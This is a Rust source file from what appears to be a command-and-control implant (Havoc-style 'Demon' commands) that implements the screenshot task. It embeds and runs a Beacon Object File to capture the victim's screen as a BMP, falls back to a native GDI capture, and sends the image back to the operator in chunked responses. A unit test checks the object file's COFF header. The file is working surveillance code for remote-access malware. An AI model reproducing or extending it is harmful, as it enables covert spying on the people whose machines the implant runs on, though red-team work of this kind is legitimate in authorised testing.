//! 2510 截图 handler。

use red_cell_common::demon::DemonCommand;
use tracing::{debug, warn};

use super::chunk_bof::{ChunkedBofOutcome, run_once};
use super::{DispatchResult, Response, write_bytes_le, write_u32_le};

// ─── 2510 截图 BOF ─────────────────────────────────────────────────────────

/// 2510 截图 BOF 的 COFF 目标文件，编译自 `bofs/screenshot/screenshot.c`。
///
/// 只在 Windows 上参与编译：非 Windows 构建没有 BOF 加载器。
#[cfg(windows)]
const SCREENSHOT_BOF_OBJECT: &[u8] = include_bytes!("../../bofs/screenshot/screenshot.o");

// ─── COMMAND_SCREENSHOT (2510) ──────────────────────────────────────────────

/// Handle a `CommandScreenshot` task: capture the screen and return BMP bytes.
///
/// The screenshot command takes no arguments from the server.
///
/// 优先走 BOF（`bofs/screenshot/screenshot.c`）：BMP 头拼装和 GDI 调用放进
/// 可替换的 `.o`，结果经 `SlEmitChunk` 分片回传；加载器不可用或 BOF 异常时
/// 回落下面的原生实现，行为不变。
///
/// Outgoing payload (LE): `[success: u32][image_len: u32][image_bytes…]`
///
/// On success, `success = 1` and `image_bytes` contains a 24-bit BMP file.
/// On failure (unsupported platform or GDI error), `success = 0`.
pub(super) fn handle_screenshot(request_id: u32) -> DispatchResult {
    #[cfg(windows)]
    if let Some(result) = run_screenshot_bof(request_id) {
        return result;
    }

    #[cfg(not(windows))]
    let _ = request_id;

    native_screenshot_result()
}

/// 原生抓屏回包：`[success u32 LE][image_len u32 LE][BMP]`。
///
/// BOF 路径不可用时由 [`handle_screenshot`] 调用；单测也直接调它来校验原生
/// 回包格式，避免依赖 BOF 是否可用。
pub(super) fn native_screenshot_result() -> DispatchResult {
    let bmp = crate::platform::capture_screenshot();
    let mut out = Vec::new();
    match bmp {
        Some(data) if !data.is_empty() => {
            write_u32_le(&mut out, 1); // success
            write_bytes_le(&mut out, &data);
        }
        _ => {
            write_u32_le(&mut out, 0); // failure
        }
    }
    DispatchResult::Respond(Response::new(DemonCommand::CommandScreenshot, out))
}

/// 用 BOF 抓一次屏。
///
/// 返回 `None` 表示 BOF 路径不可用（加载器缺失、符号没解析、异常、零分片），
/// 调用方应回落原生抓屏；`Some` 是已经编好分片回包的结果。
#[cfg(windows)]
fn run_screenshot_bof(request_id: u32) -> Option<DispatchResult> {
    match run_once(SCREENSHOT_BOF_OBJECT, &[], request_id) {
        ChunkedBofOutcome::Unavailable => {
            debug!("CommandScreenshot: BOF 加载器不可用，回落原生抓屏");
            None
        }
        ChunkedBofOutcome::Failed(message) => {
            warn!(%message, "CommandScreenshot: BOF 执行异常，回落原生抓屏");
            None
        }
        ChunkedBofOutcome::Chunks(chunks) if chunks.is_empty() => {
            // BOF 自己一定会发失败响应；零分片说明执行路径被提前打断，
            // 这时补一次原生抓屏比让操作员干等更可靠。
            warn!("CommandScreenshot: BOF 未产出任何分片，回落原生抓屏");
            None
        }
        ChunkedBofOutcome::Chunks(chunks) => Some(DispatchResult::MultiRespond(
            chunks
                .into_iter()
                .map(|payload| Response::new(DemonCommand::CommandInlineExecute, payload))
                .collect(),
        )),
    }
}

// ─── BOF 结构测试 ────────────────────────────────────────────────────────────

#[cfg(all(test, windows))]
mod bof_tests {
    use super::SCREENSHOT_BOF_OBJECT;

    /// COFF 头：机种必须是 x86-64（0x8664），节数不能为 0。
    ///
    /// 防的是误提交 ELF / PE 可执行文件或空文件；重新生成请用
    /// `bofs/build-bof.ps1`。
    #[test]
    fn screenshot_bof_is_x64_coff() {
        assert!(SCREENSHOT_BOF_OBJECT.len() > 20, "BOF 目标文件过短");
        let machine = u16::from_le_bytes([SCREENSHOT_BOF_OBJECT[0], SCREENSHOT_BOF_OBJECT[1]]);
        let sections = u16::from_le_bytes([SCREENSHOT_BOF_OBJECT[2], SCREENSHOT_BOF_OBJECT[3]]);
        assert_eq!(machine, 0x8664, "BOF 必须是 x86-64 COFF");
        assert!(sections > 0, "BOF 至少要有一个节");
    }
}
